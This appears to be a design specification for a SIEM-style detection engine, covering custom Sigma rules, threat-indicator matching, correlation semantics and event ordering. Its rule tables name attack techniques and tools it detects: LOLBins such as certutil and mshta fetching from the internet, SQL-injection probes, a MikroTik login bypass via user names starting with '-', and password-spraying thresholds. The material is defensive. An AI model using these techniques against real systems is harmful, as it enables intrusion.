Until S30 a rule was a file of the repository, and writing one meant changing the installation. Now somebody who is signed in writes it in the dashboard: from nothing, from an event, or as a copy of another rule. It is the text of a Sigma rule, it runs on the same engine as the others, and it is kept in the database (§8.10). `routes/own-rules.ts` has the requests.

**What is wrong with a text** (`detection/check.ts`, `check-text.ts`). `POST /api/rules/check` answers with a list of problems. Each one has a code, what it is about as it is written, its line and, when it is a word that looks like another, what was probably meant. The dashboard says it in its language, with one sentence for each code, and the server never sends sentences.

- **An error** is what stops the engine from reading or running the rule. A text with one is not kept, so there is no rule that is on and cannot run because of how it is written. The check and the engine agree on every rule of the repository, and a test says so.
- **A warning** is what is probably a mistake and does not stop the rule: a key that Sigma does not have, a selection that the condition does not use, a field that neither the last events of those logs nor other rules have, logs that nothing brings, and what `npm run rules:lint` looks for ([DETECTION.md](DETECTION.md#rule-lint)).
- **What the engine understands** goes with it when there is no error: its level and techniques, whether its logs arrive (§5.11), and which rules would raise no alerts of their own because of it.

**What it would find** (`trials.ts`, `detection/tried.ts`). `POST /api/rules/try` runs a text that nobody has kept, and writes nothing down. It takes the events of the last days, one event, or a line that somebody pastes. With the last days it looks at an hour, then at a day and then at a week, and answers with the longest one that there was time for in four seconds. When nothing matches it shows the event that comes closest, with each thing that the rule asks for next to what the event says there. A rule can be tried before it has a title.

**Apart from the live engine.** A text is read, compiled and tried in a room of its own (`createRoom`): its field names go in another table, which goes away with it. Each pause of whoever writes leaves nothing behind.

**What it may cost.** The rules look at texts that an attacker chooses. What the expressions of a rule ask for is known when they are read (§5.6), and all of them together can ask for 4,000 operations for each character and keep 60,000 numbers in memory. With more than that the rule has an error with its line, and no more of them are compiled. The rule of SigmaHQ that asks for most asks for 295. A text can say 30,000 values once its aliases are read, as many as it could write one by one: an alias of YAML is a few characters that stand for a whole list (S25-S30 review). All the rules of the dashboard together can have 1,000,000 characters, because the engine has each one in memory and reads all of them again when one changes; somebody who already has more can only make them shorter. And 10,000,000 can be kept in a day, since each text that a rule has had stays (S57).

**Keeping one.**

- A new rule is **off**. Somebody turns it on, which is another request and another row of the audit log.
- A change counts from the next event on, and a rule that was on stays on. What a correlation had counted stays when it still asks for the same, and is forgotten when it does not (`correlationFingerprint`).
- A change says from which version it was begun. When that is not the last one it is refused with `409`, so nobody undoes what another person did without knowing.
- A change or a deletion that would leave another rule unable to run is refused, and the answer names them.
- Deleting a rule ends its exceptions and forgets its state and its last hunt. Its alerts stay, with the author and the licence that they had.
- The changes go one at a time in the server. If the database stops answering right after one, the engine cannot read it: the answer is `503`, the change is stored all the same, and the pipeline reads it before its next batch.

**Next to the rules of the repository.** `addRules` makes a new rule set from the one that was compiled at startup and the own rules, which takes 9 ms with one and 255 ms with the 500 that there can be. What the own rules look for is in an index of their own, over that of the repository, which goes away with them. When a version of Ámbar brings a rule with the id of an own one, the own one is the one that runs. A name that two rules have is that of the repository. A rule that could run and cannot any more, because a newer version of Ámbar came with other rules, stays: the list shows it as one that does not run, and the log names it.

**Correlations.** An own correlation can count what any rule finds. The rules that it refers to raise no alerts of their own only while it is on (D-010 with S30-05), because it was somebody here who decided it, and turning it off leaves everything as it was.

**A copy of a rule of SigmaHQ** begins with what the DRL 1.1 asks to keep: its author, a link to it and the licence, and `related` with its id. While `related` says that it is made from that rule, taking away any of the other three is an error (`attribution`), so its alerts say whose rule it was.

### 5.13 Threat indicators (S27)

A list of indicators has addresses, networks, names of the internet and hashes of files (MD5, SHA-1 or SHA-256) that somebody calls dangerous (`packages/server/src/indicators/`, [decisions/S27.md](decisions/S27.md)). Every event is compared with the lists that are on, before it is stored.

**What of an event is compared** (`values.ts`), in the order in which it matters: the hashes of files (`Hashes` of Sysmon without `IMPHASH`, which many files share, and `analyticscksum` and `filehash` of FortiOS), the names (`dns.question.name`, `destination.domain`, and `hostname` and `qname` of FortiOS), what a name led to (`QueryResults`), where the machine goes (`destination.ip`) and who asked (`source.ip`). An address is also in each network that has it, and a name is under each of those that it ends with.

**What the event says then.** The first of those that a list has is written in the event:

| Field | |
| --- | --- |
| `threat.indicator.value` | what the list has: `203.0.113.0/24`, `evil.example` |
| `threat.indicator.type` | `address`, `domain` or `file` |
| `threat.enrichments.matched.field` | the field of the event where it was |
| `threat.feed.name` | the names of the lists that have it, with a comma between them |

An event with `threat.indicator.value` also has the logsource `{ category: threat_indicator }`, when it arrives and when it is read back (`db/logsources.ts`). Only the four rules of `rules/centinela/threat/`, and those that somebody writes for that category, look at it. A log that brings fields with these names loses them.

**How.** A pipeline reads the lists before its first batch, and its batches wait for that, as for the rules. `filter.ts` keeps 64 bits of a hash of each indicator in one table, 16 MB for a million, and says which values may be in a list. Those are asked to the database once for each batch, which says in which list each one is and leaves out what is past its date. If it does not answer, the event says what it has and not in which list. `matcher.ts` puts it together.

**When a list changes** the server reads all of them again, in the background, and the new table takes the place of the other between two events. It asks once a minute whether one changed, for what another process did.

**Looking back** (`look-back.ts`). What is new in the lists is looked for in what was stored before, from today to the past. For each day PostgreSQL gives the different values of the fields above, the filter says which may be new indicators, and only the events with those are read. What is found is written in the stored event, and the same rules raise the alert, in an engine of its own with their levels and their exceptions. An event has one mark, so one that already says something of a list is only looked at again for what says more, in the order above: the hash of its file takes the place of its address, as it would have when it arrived (S55). A list that is in 10,000 events of the past is left, the page says so, and the others go on. Correlations do not see these events: their time is over.

**What a list finds most** (S61). A list that finds too much nearly always does it for one or two of its entries. Its page counts them with the search of events (§8.7): the five values of `threat.indicator.value` that are in most events of the last 30 days whose `threat.feed.name` names the list, each one with its events a click away.

**What is not read of a file.** Of each reason the answer says how many lines there are and the first five. All of them stay out but one: a line whose date nobody can read (`bad-date`) goes in without an end of its own, because an entry that stays too long is better than one that is not looked for. The link that a list gives for an entry is kept only when it goes where it seems, so not with a user before its host.

## 6. Correlation engine

Format: the Sigma correlation rules specification 2.1.0. Example:

```yaml
title: SSH brute force from a single source
id: 6c1f0b6e-5f5a-4e61-9a0e-1f2b3c4d5e6f
name: centinela-ssh-bruteforce
status: experimental
description: Ten or more failed SSH logins from one source IP within five minutes.
author: DavidRamPari
correlation:
  type: event_count
  rules:
    - centinela-ssh-auth-failure
  group-by:
    - source.ip
    - host.name
  timespan: 5m
  condition:
    gte: 10
  generate: false
level: high
tags:
  - attack.credential-access
  - attack.t1110.001
falsepositives:
  - Automation retrying with an expired password
```

Semantics:

- `rules` reference other rules by `name` (preferred) or `id`. A reference can point to a Sigma rule or to another correlation rule (chaining). Unknown references and cycles make the correlation unsupported.
- Chaining: when a referenced correlation fires, that firing counts as one match for the outer correlation, at the time of its last contributing event and with the group-by values of its group. The inner rule's `group-by` must contain every field of the outer `group-by`. Evaluate correlations in dependency order.
- `group-by` values come from `fields`; an event missing a group-by field does not take part in that correlation. What only differs in its capitals is one group, and one value for `value_count` (S63). Group key format: `field=value` pairs joined by `,` in the declared order, each value as it was first seen in that window.
- `timespan`: integer plus `s`, `m`, `h` or `d`.
- `event_count`: number of matches for the group within the window, which is `[t − timespan, t]` for a condition that a match decides (below). An event that several of the listed rules match is one match for a group, here and in every type but the temporal ones, which ask which rules matched. One whose line says that it happened several times counts as many, up to a thousand: rsyslog writes `message repeated 5 times` in place of five lines that are the same (`syslog.repeat_count`, S75). So does its number in a sum, an average or a percentile, and a value that is counted is one all the same.
- `value_count`: number of distinct values of `condition.field` within the window. Several fields count as one value, all of them together.
- `value_sum`, `value_avg`, `value_median` and `value_percentile` (S24): of the numbers in `condition.field`. `condition.percentile` is 0 to 100, and the median is the percentile 50; between two numbers it takes the part of the way, as PostgreSQL's `percentile_cont` does. A number is a decimal one, with a sign, a fraction or an exponent; a match whose field says something else does not take part.
- `temporal`: every referenced rule matched at least once for the group within the window, in any order. `temporal_ordered`: in the listed order. With a `condition`, it is about how many different rules did (S24), and `temporal_ordered` counts the steps of the longest run that is in order. Each of its steps is another event than the one before (S57); for `temporal`, one event can match several rules.
- `condition` operators: `gt`, `gte`, `lt`, `lte`, `eq` and `neq`; several combine with AND. A condition that no number meets makes the rule unsupported, and so does an operator that the type cannot use: a rule that would never say anything has to say it when it is loaded.
- `aliases` (S24): a name for what the events of each rule call differently, usable in `group-by` and in `condition.field`. It has to give a field for every rule that the correlation lists, by `name` or `id`.
- When a correlation fires, emit one candidate linking the contributing events (at most 100), then clear that group's window so the next alert needs a fresh window. The event that completed it is in that alert, so what else it matches does not begin the next window (S57).
- `generate` (default `false`), inside of `correlation` or beside it, where the specification has it (S57): when false, the Sigma rules it references are building blocks and do not create alerts of their own. A Sigma rule is a building block only if every correlation that references it has `generate: false`. Referenced correlation rules keep alerting either way (Centinela's choice, D-010; pySigma silences them too).
- Event time only: the engine never reads a clock. The pipeline hands it events in order with their detection time (§6.2). An event that still arrives out of order is accepted up to 60 s behind its group's newest match. What is older than that has a window of its own, beside the one of now, in the rules that a match decides (`correlation/beside.ts`, S80): the log of last month that is uploaded after the one of this week counts as it would have when it was new. What comes in it is in order among itself, as the lines of a file are, and when something is more than 60 s behind that window too, as the file of the month before, it begins again there. In the rules that time decides, what is that old is stored and ignored. A group is evicted one `timespan` after it last took a match, counted on the watermark (the newest detection time seen). For events in order that is the match's own time. A late match is evaluated with the watermark already ahead of it, so its group stays open for one `timespan` from that moment: a machine whose clock is behind, or one sending what it held back during an outage, keeps its windows from one request to the next (`docs/decisions/S12.md`, S12-07).

**What decides a correlation (S24).** "Ten or more" is true from the tenth match on, and the match that makes it true can say so. "Fewer than ten" is true of every window when its first match comes, and only its end can tell. So there are three ways (`decidedBy`, worked out when the rule is loaded):

| The condition | What decides | The window |
| --- | --- | --- |
| Only `gt` and `gte`, for what grows with each match: `event_count`, `value_count`, `value_sum` and both temporal types | The match that reaches the number | Slides: `[t − timespan, t]` at each match |
| One that only zero meets: `lt: 1`, `lte: 0`, `eq: 0` | A silence: a whole timespan after the last match of the group | From that match |
| Any other: upper limits, ranges, `eq`, `neq`, and every average, median and percentile | The end of a window, once | Begins with the first match of the group and lasts one timespan; the next one begins with the next match |

- **A group is known from its first match.** A backup that never ran is no group, and the rule says nothing of it. Once it ran, a day without it is told.
- **Time is event time here too.** What ends is decided when the detector's clock, which the events of every source move, gets there. That is before the event that moved it is evaluated, and in the order in which things ended. A group whose own events are far behind that clock is also decided by them. If nothing arrives from anywhere, nothing is decided: that is what the monitor of silent hosts is for (§7.1), which reads the server's clock.
- **Each decision waits a minute more,** or a timespan when that is less, for the events that arrive late. So a silence that is only some seconds longer than the timespan can go untold.
- **Once each.** A window that meets the condition fires when it is decided, and one that zero would meet too, as `lt: 5`, does not fire again for the silence after it. When the window had enough and then nothing comes for a whole timespan, that fires.
- **The alert of a silence** links the last events that there were, and `lastSeen` is the end of the timespan without any. The candidate also says since when (`silentSince`).
- **Chaining works the same.** A silence, or a window that ended, is a match of the outer correlation at that time.
- **A rule that is disabled is not a silence.** While one of the rules it refers to is, a correlation that time decides takes no matches and forgets what it had.
- **What is kept of a group is bounded.** A thousand matches one by one (`correlation/state.ts`). When there can be more, a sum keeps up to a thousand and joins those of each five hundredth of the timespan past that, so what leaves the window can leave that much later (`tally.ts`). A window keeps its count, its sum, up to 1,001 different values, and the numbers of a percentile: a thousand of them exactly, and past that one of every two for both, so the answer is within one percent of the numbers around it up to a million (`window.ts`, `numbers.ts`).

### 6.1 Centinela's rules

S2 writes these rules exactly as specified; S1 uses the same names in `samples/ground-truth.json`. Thresholds are set so the scenarios in §4.3 fire and the background traffic does not.

Base rules (`rules/centinela/`, Sigma format, ECS-style fields from §3.1):

| Name | Logsource | Detection | Level | Used by |
| --- | --- | --- | --- | --- |
| `centinela-ssh-auth-failure` | `product: linux`, `service: sshd` | `event.action: ssh_login` and `event.outcome: failure`, and not `ssh.method: publickey` (S89) | low | ssh-bruteforce, ssh-password-spraying (building block) |
| `centinela-ssh-auth-success` | `product: linux`, `service: sshd` | `event.action: ssh_login` and `event.outcome: success` | informational | ssh-bruteforce-success, ssh-password-spraying-success (building block) |
| `centinela-ssh-unknown-user` | `product: linux`, `service: sshd` | `event.action: ssh_invalid_user` and `source.ip` in a private range, that of the VPNs or the machine itself (S62) | low | ssh-password-spraying (building block) |
| `centinela-sudo-auth-failure` | `product: linux`, `service: sudo` | `event.action: sudo_auth_failure` | low | alerts on its own |
| `centinela-sudo-user-not-in-sudoers` | `product: linux`, `service: sudo` | `event.action: sudo_not_in_sudoers` | medium | alerts on its own |
| `centinela-user-created` | `product: linux`, `service: auth` | `event.action: user_created` | low | privileged-account-created (also alerts) |
| `centinela-user-added-to-privileged-group` | `product: linux`, `service: auth` | `event.action: user_added_to_group` and `group.name` in `sudo`, `wheel`, `root` | medium | privileged-account-created (also alerts) |
| `centinela-user-added-to-adm-group` | `product: linux`, `service: auth` | the same with `adm`, which reads the logs and gives no root (S79) | medium | alerts on its own |
| `centinela-web-not-found` | `category: webserver` | `http.response.status_code: 404` | informational | web-scanning-burst (building block) |
| `centinela-web-request-cut` | `category: webserver` | `log.flags: truncated` (S70) | medium | alerts on its own |
| `centinela-web-sql-injection-probe` | `category: webserver` | in the address, what a tool asks to know whether it can inject: to wait, two numbers or two texts that are compared, a function that fails (S79); not what was answered with 404 | medium | alerts on its own |
| `centinela-win-lolbin-network-connection` | `product: windows`, `category: network_connection` | `Image` ends with `\certutil.exe`, `\bitsadmin.exe`, `\mshta.exe` or `\regsvr32.exe`, `Initiated: 'true'`, `DestinationIp` outside private, loopback, link-local and unique-local ranges (S5) | medium | alerts on its own |
| `centinela-win-lolbin-file-drop` | `product: windows`, `category: file_event` | the same `Image` list, `TargetFilename` not in `\CryptnetUrlCache\` or `\INetCache\` (S5) | medium | alerts on its own |
| `centinela-win-logon-failure` | `product: windows`, `service: security` | `event.action: windows_logon` and `event.outcome: failure` (S13) | low | win-bruteforce (building block) |
| `centinela-win-logon-success` | `product: windows`, `service: security` | `event.action: windows_logon` and `event.outcome: success` (S13), but for `ANONYMOUS LOGON` (`S-1-5-7`) and the accounts of machines, which end in `$` (S62) | informational | win-bruteforce-success (building block) |
| `centinela-win-logon-failure-remote` | `product: windows`, `service: security` | `event.action: windows_logon`, `event.outcome: failure` and a `source.ip` that is not the one of the machine itself (S63); not the accounts of machines | low | win-password-spraying (building block) |
| `centinela-win-logon-failure-local` | `product: windows`, `service: security` | the same without a `source.ip`, or with the one of the machine itself (S63) | low | win-password-spraying-no-address (building block) |
| `centinela-win-logon-failure-ssh` | `product: windows`, `service: security` | `event.action: windows_logon`, `event.outcome: failure` and a `ProcessName` that ends with `\sshd.exe` or `\sshd-session.exe` (S83) | low | win-ssh-bruteforce-no-address (building block) |
| `centinela-win-kerberos-failure` | `product: windows`, `service: security` | `event.action: kerberos_logon`, `event.outcome: failure` and `Status` in `0x6`, `0x12`, `0x18` (S63); not the accounts of machines | low | win-password-spraying, win-kerberos-bruteforce (building block) |
| `centinela-win-kerberos-success` | `product: windows`, `service: security` | `event.action: kerberos_logon` and `event.outcome: success` (S63); not the accounts of machines | informational | win-kerberos-bruteforce-success (building block) |
| `centinela-win-ntlm-failure` | `product: windows`, `service: security` | `event.action: ntlm_logon`, `event.outcome: failure` and `Status` in `0xc0000064`, `0xc000006a`, `0xc0000234`, `0xc0000072` (S63); not the accounts of machines | low | win-password-spraying-no-address (building block) |
| `centinela-win-audit-log-cleared` | `product: windows`, `service: security` | `event.action: audit_log_cleared` (S13) | high | alerts on its own |
| `centinela-win-local-admin-group-member-added` | `product: windows`, `service: security` | `event.action: user_added_to_group` and `group.id: S-1-5-32-544`, the built-in Administrators group in every language (S13) | medium | alerts on its own |
| `centinela-m365-signin-failure` | `product: m365`, `service: audit` | `event.action: m365_signin` and `event.outcome: failure` (S17, `rules/centinela/m365/`) | low | m365-bruteforce (building block) |
| `centinela-m365-password-failure` | `product: m365`, `service: audit` | the same, when the reason is the account or the password (`ErrorNumber` or `ErrorCode` 50034, 50053, 50056, 50057, 50064 or 50126, or its name in `LogonError`), and not a second factor that is still to be given (S63) | low | m365-password-spraying (building block) |
| `centinela-m365-signin-success` | `product: m365`, `service: audit` | `event.action: m365_signin` and `event.outcome: success` (S17) | informational | m365-bruteforce-success (building block) |
| `centinela-m365-mail-forwarding-external` | `product: m365`, `service: audit` | `event.action` in `m365_inbox_rule_created`, `m365_inbox_rule_changed`, `m365_mailbox_changed`, `m365.forward_external: 'true'`, not `event.outcome: failure` (S17) | high | alerts on its own |
| `centinela-m365-admin-role-granted` | `product: m365`, `service: audit` | `event.action: m365_role_member_added`, not `event.outcome: failure` (S17) | high | alerts on its own |
| `centinela-m365-mfa-removed` | `product: m365`, `service: audit` | `event.action` in `m365_mfa_disabled`, `m365_mfa_method_removed`, not `event.outcome: failure` (S17) | high | alerts on its own |
| `centinela-fortigate-vpn-login-failure` | `product: fortigate`, `service: event` | `event.action: vpn_login` and `event.outcome: failure` (S64, `rules/centinela/fortigate/`) | low | vpn-password-spraying, vpn-password-spraying-distributed, vpn-bruteforce (building block) |
| `centinela-fortigate-vpn-login-success` | `product: fortigate`, `service: event` | `event.action: vpn_tunnel_up` and `event.category: authentication` (S64) | informational | vpn-password-spraying-success, vpn-bruteforce-success (building block) |
| `centinela-fortigate-admin-login-failure` | `product: fortigate`, `service: event` | `event.action` in `admin_login`, `admin_login_blocked`, `event.outcome: failure`, not from the firewall itself (S64) | low | firewall-admin-bruteforce (building block) |
| `centinela-fortigate-admin-login-success` | `product: fortigate`, `service: event` | `event.action: admin_login` and `event.outcome: success` (S64) | informational | firewall-admin-bruteforce-success (building block) |
| `centinela-fortigate-admin-login-from-internet` | `product: fortigate`, `service: event` | the same with a `source.ip` outside of the private ranges, that of the VPNs and the machine itself (S64) | high | alerts on its own |
| `centinela-fortigate-config-downloaded` | `product: fortigate`, `service: event` | `event.action: config_download`, not `event.outcome: failure` (S64) | medium | alerts on its own |
| `centinela-mikrotik-admin-login-failure` | `product: mikrotik` | `event.action: admin_login` and `event.outcome: failure` (S66, `rules/centinela/mikrotik/`) | low | firewall-admin-bruteforce (building block) |
| `centinela-mikrotik-admin-login-success` | `product: mikrotik` | `event.action: admin_login` and `event.outcome: success` (S66) | informational | mikrotik-admin-bruteforce-success (building block) |
| `centinela-mikrotik-admin-login-from-internet` | `product: mikrotik` | the same with a `source.ip` outside of the private ranges, that of the VPNs and the machine itself (S66) | high | alerts on its own |
| `centinela-mikrotik-ssh-bypass-attempt` | `product: mikrotik` | `event.action: admin_login`, `event.outcome: failure` and a `user.name` that begins with `-` (S66) | medium | alerts on its own |
| `centinela-mikrotik-ssh-bypass` | `product: mikrotik` | a `user.name` that begins with `-`, in an `admin_login` that worked or in a `config_change` (S66) | critical | alerts on its own |
| `centinela-mikrotik-flagged` | `product: mikrotik` | `event.action: config_flagged` (S66) | high | alerts on its own |
| `centinela-mikrotik-user-added` | `product: mikrotik` | `event.action: config_change` and a `mikrotik.change` from `user ` to ` added` (S66) | medium | alerts on its own |
| `centinela-mikrotik-script-scheduled` | `product: mikrotik` | `event.action: config_change` and `scheduled` in `mikrotik.change` (S66) | medium | alerts on its own |
| `centinela-mikrotik-way-in-opened` | `product: mikrotik` | `event.action: config_change` of SOCKS, of a server of VPN, of a new `ppp secret` or of a new client of VPN, not with `enabled=no` (S66) | medium | alerts on its own |
| `centinela-mikrotik-dns-changed` | `product: mikrotik` | `event.action: config_change` and `mikrotik.change: dns changed` (S66) | medium | alerts on its own |
| `centinela-mikrotik-log-changed` | `product: mikrotik` | `event.action: config_change` and a `mikrotik.change` that begins with `log ` and ends in `changed`, `removed` or `disabled`, or in `added` with `disabled=yes` in the command (S66) | medium | alerts on its own |
| `centinela-mikrotik-vpn-login-failure` | `product: mikrotik` | `event.action: vpn_login` and `event.outcome: failure` (S66) | low | vpn-password-spraying-distributed, vpn-bruteforce (building block) |
| `centinela-mikrotik-vpn-login-success` | `product: mikrotik` | `event.action: vpn_tunnel_up` and `event.category: authentication` (S66) | informational | mikrotik-vpn-bruteforce-success (building block) |

Correlation rules (`rules/correlation/`):

| Name | Type | Rules | Group-by | Timespan | Condition | `generate` | Level | ATT&CK |
| --- | --- | --- | --- | --- | --- | --- | --- | --- |
| `centinela-ssh-bruteforce` | `event_count` | `centinela-ssh-auth-failure` | `source.ip`, `host.name` | 5m | `gte: 10` | false | high | T1110.001 |
| `centinela-ssh-password-spraying` | `value_count` (`field: user.name`) | `centinela-ssh-auth-failure`, `centinela-ssh-unknown-user` | `source.ip` | 10m | `gte: 10` | false | high | T1110.003 |
| `centinela-ssh-password-spraying-success` | `temporal_ordered` | `centinela-ssh-password-spraying`, `centinela-ssh-auth-success` | `source.ip` | 30m | — | false | critical | T1110.003, T1078 |
| `centinela-ssh-bruteforce-success` | `temporal_ordered` | `centinela-ssh-bruteforce`, `centinela-ssh-auth-success` | `source.ip` | 30m | — | false | critical | T1110.001, T1078 |
| `centinela-privileged-account-created` | `temporal_ordered` | `centinela-user-created`, `centinela-user-added-to-privileged-group` | `user.name`, `host.name` | 10m | — | true | high | T1136.001, T1098 |
| `centinela-web-scanning-burst` | `event_count` | `centinela-web-not-found` | `source.ip`, `host.name` | 2m | `gte: 50` | false | medium | T1595.002 |
| `centinela-win-bruteforce` | `event_count` | `centinela-win-logon-failure` | `source.ip`, `host.name` | 5m | `gte: 10` | false | high | T1110.001 |
| `centinela-win-password-spraying` | `value_count` (`field: user.name`) | `centinela-win-logon-failure-remote`, `centinela-win-kerberos-failure` | `source.ip` | 5m | `gte: 5` | false | high | T1110.003 |
| `centinela-win-password-spraying-no-address` | `value_count` (`field: user.name`) | `centinela-win-ntlm-failure`, `centinela-win-logon-failure-local` | `host.name` | 5m | `gte: 5` | false | high | T1110.003 |
| `centinela-win-ssh-bruteforce-no-address` | `event_count` | `centinela-win-logon-failure-ssh` | `host.name` | 5m | `gte: 10` | false | medium | T1110.001 |
| `centinela-win-kerberos-bruteforce` | `event_count` | `centinela-win-kerberos-failure` | `source.ip`, `user.name` | 5m | `gte: 20` | false | high | T1110.001 |
| `centinela-win-kerberos-bruteforce-success` | `temporal_ordered` | `centinela-win-kerberos-bruteforce`, `centinela-win-kerberos-success` | `source.ip`, `user.name` | 30m | — | false | critical | T1110.001, T1078.002 |
| `centinela-win-bruteforce-success` | `temporal_ordered` | `centinela-win-bruteforce`, `centinela-win-logon-success` | `source.ip` | 30m | — | false | critical | T1110.001, T1078 |
| `centinela-m365-bruteforce` | `event_count` | `centinela-m365-signin-failure` | `user.name`, `host.name` | 10m | `gte: 10` | false | high | T1110.001 |
| `centinela-m365-password-spraying` | `value_count` (`field: user.name`) | `centinela-m365-password-failure` | `source.ip`, `host.name` | 5m | `gte: 5` | false | high | T1110.003 |
| `centinela-m365-bruteforce-success` | `temporal_ordered` | `centinela-m365-bruteforce`, `centinela-m365-signin-success` | `user.name`, `host.name` | 30m | — | false | high | T1110.001, T1078.004 |
| `centinela-vpn-password-spraying` | `value_count` (`field: user.name`) | `centinela-fortigate-vpn-login-failure` | `source.ip` | 30m | `gte: 5` | false | high | T1110.003 |
| `centinela-vpn-password-spraying-success` | `temporal_ordered` | `centinela-vpn-password-spraying`, `centinela-fortigate-vpn-login-success` | `source.ip` | 1h | — | false | critical | T1110.003, T1133, T1078 |
| `centinela-vpn-password-spraying-distributed` | `value_count` (`field: user.name`) | `centinela-fortigate-vpn-login-failure`, `centinela-mikrotik-vpn-login-failure` | `host.name` | 1h | `gte: 20` | false | medium | T1110.003 |
| `centinela-vpn-bruteforce` | `event_count` | `centinela-fortigate-vpn-login-failure`, `centinela-mikrotik-vpn-login-failure` | `user.name`, `host.name` | 30m | `gte: 10` | false | high | T1110.001 |
| `centinela-vpn-bruteforce-success` | `temporal_ordered` | `centinela-vpn-bruteforce`, `centinela-fortigate-vpn-login-success` | `user.name`, `host.name` | 1h | — | false | high | T1110.001, T1133, T1078 |
| `centinela-firewall-admin-bruteforce` | `event_count` | `centinela-fortigate-admin-login-failure`, `centinela-mikrotik-admin-login-failure` | `source.ip`, `host.name` | 10m | `gte: 10` | false | high | T1110.001 |
| `centinela-firewall-admin-bruteforce-success` | `temporal_ordered` | `centinela-firewall-admin-bruteforce`, `centinela-fortigate-admin-login-success` | `source.ip` | 30m | — | false | critical | T1110.001, T1078 |
| `centinela-mikrotik-admin-bruteforce-success` | `temporal_ordered` | `centinela-firewall-admin-bruteforce`, `centinela-mikrotik-admin-login-success` | `source.ip` | 30m | — | false | critical | T1110.001, T1078 |
| `centinela-mikrotik-vpn-bruteforce-success` | `temporal_ordered` | `centinela-vpn-bruteforce`, `centinela-mikrotik-vpn-login-success` | `user.name`, `host.name` | 1h | — | false | high | T1110.001, T1133, T1078 |

A staff member who mistypes a password twice and then logs in never reaches `centinela-ssh-bruteforce`, so `centinela-ssh-bruteforce-success` (which chains on it) cannot fire on background traffic. The pair of the spraying is for whoever goes slowly, and a hurried one raises both. A server that only takes keys never asks for a password, so all that it writes of a name that it does not have is `Invalid user`. From inside of the network those count as names that were tried. From the Internet they do not: they come all day, and none can get in (S62). The Windows pair works the same way; a sign-in at the console carries no source address or that of the machine itself (Windows logs `-` or `127.0.0.1`), and the brute force counts by host, so the typos of many machines never add up. The spraying counts one address over all the hosts, so it leaves that one out, and what has no address is counted by host (S63). A domain controller sees the sign-ins of the whole domain: by Kerberos with the address of whoever asks, and by NTLM without it. The Kerberos brute force and the entry after it go by address and account, because somebody usually works on the machine that a password is tried from. The Microsoft 365 pair (S17) groups by account and connector instead of address: attacks on cloud accounts come from many addresses, and the host is the connector, so the same account name in two organizations is two groups. Its success is `high`, not `critical`: without the device or the address, a sign-in after failures says less than a shell on a server ([decisions/S17.md](decisions/S17.md), S17-11). The ones of the VPN and of the administration of a firewall (S64) have longer windows, because a FortiGate stops taking tries from an address for a minute after two failures in the VPN and after three in the administration, or for as long as it is told.

### 6.2 Ordering of live events (S12)

With several machines sending at the same moment, batches interleave, and three things depend on the order of evaluation: which events a correlation fires on, whether its window was already cleared, and whether a match folds into an open alert (§7). The pipeline makes the result independent of arrival order, within a stated bound.

**Definitions.**

- *Evaluation* of an event is `Detector.process` followed by `AlertSink.upsert` and publishing.
- *Detection time* is `min(ts, receivedAt)`: an event cannot have happened after Centinela received it. The stored `ts` is never changed. The detector and the alerts it raises only ever see detection time.
- The *order key* is `(detection time, host, source, id)`. Ids are assigned in line order, so the events of one stream keep the order they were written in, and the key does not depend on how streams interleave.
- The *reference run* stores a set of events, in any order of streams, and evaluates them in order-key order.

**Rules** (`packages/server/src/pipeline/reorder.ts` and `orchestrator.ts`).

1. Events are stored on arrival and then enter the reorder buffer. Evaluation happens when an event leaves it.
2. `horizon` is the newest detection time seen minus `REORDER_WINDOW_SECONDS`. After each batch enters, every buffered event at or before the horizon is released, in order-key order.
3. When no ingest call has arrived for `REORDER_IDLE_MS`, everything buffered is released. The wall clock decides when to stop waiting; it never enters the evaluation of a rule. The time is counted from the end of the last call that left something waiting, and a call that is still running when it passes starts the wait again. The pieces of an old log leave nothing waiting, so what arrives while somebody uploads one does not wait for its end (S80).
4. The buffer holds at most `REORDER_MAX_EVENTS`; when it is full the oldest events are released early.
5. An event that arrives with an order key before the last released one is *late*. It is evaluated on arrival, before the events its batch releases, and counted (`ingest_streams.late`, `IngestSummary.late`, `Pipeline.stats().late`). Correlations treat it as §6 says.
6. An event whose `ts` is more than `MAX_FUTURE_SKEW_SECONDS` ahead of `receivedAt` is rejected (`timestamp too far in the future`), and one whose `ts` is not a date, or lies before year 1, is rejected (`invalid timestamp`). PostgreSQL has no year 0 and would refuse the event (§2.3).

**Guarantee.** If no event of a run is late and none is released early by rule 4, the alerts are those of the reference run: the same rules, dedup keys, first and last seen times, counts and linked events. Late and early events are counted, so a run can always be told to be exact or not. `test/pipeline/live-order.test.ts` checks it on the demo data, small and full, cut into batches of one to five seconds per stream and delivered in seeded shuffles.

**Why rule 6 and detection time exist.** Before S12 a single event with a far-future timestamp blinded correlation (`docs/decisions/S10.md`, S10-04): its group's newest time jumped ahead, so every real match was more than 60 seconds late and ignored, and the engine's watermark jumped, so every later flush evicted the open windows of all groups. Now the detector never receives a time ahead of the server's clock.

**Acknowledgement.** `ack=evaluated` (the default, and the only mode of the upload route and the command line) releases everything up to the call's newest event before answering, so the summary's alert counts are final. `ack=stored` answers as soon as the events are stored: `IngestSummary.pending` is how many of them still wait, and the alert counts only cover what was evaluated while the call ran. Shippers use `ack=stored`. A file replayed after another file that covered the same time arrives late, by rule 5, and is evaluated in its own order: that is how `npm run demo` and `npm run ingest` replay one file per call.

### 6.3 Detector checkpoint (S12)

Correlation windows and the reorder buffer live in memory (D-003). The server saves them so that a restart does not lose them (`detector_checkpoints`, §8.1).

- The snapshot holds, per correlation rule with open windows, its groups with their matches, or what is kept of them, and the watermark at which each last took one, also those of the window beside the one of now (`past`, S80); the ids and detection times of the buffered events; the last released order key; and the newest detection time. A rule's state is keyed by its id and a fingerprint of its correlation block (type, rules, `group-by`, timespan, thresholds, field and, when a rule uses them, the other limits, the percentile, more fields and the aliases), so state saved for a rule that changed or disappeared is dropped and the rest is kept. A correlation that takes one rule more than before keeps its state when the match that reaches the number decides it: what was counted still counts (S62).
- The snapshot is JSON, compressed, with a version. A snapshot of another version, or one that fails validation (its shape, a time no date can hold, a timestamp that is not a date), is not used: the detector starts clean and the position is kept.
- The server writes the checkpoint when it shuts down cleanly (after the last request, before the pool closes) and every `DETECTOR_CHECKPOINT_SECONDS` while something changed. The command line and the demo keep their state for the length of a run and never write one.
- On start (`Pipeline.restore`, which `ingest` waits for) the server restores the snapshot, reads the buffered events back by id, then reads every event stored after the checkpoint's position by a stream that is not the command line's, in id order, and hands them to the buffer. On its first start against a database it only marks the newest stored event as its position. The position means every event with a greater id, so the ids of this run follow those already stored (§8.5).
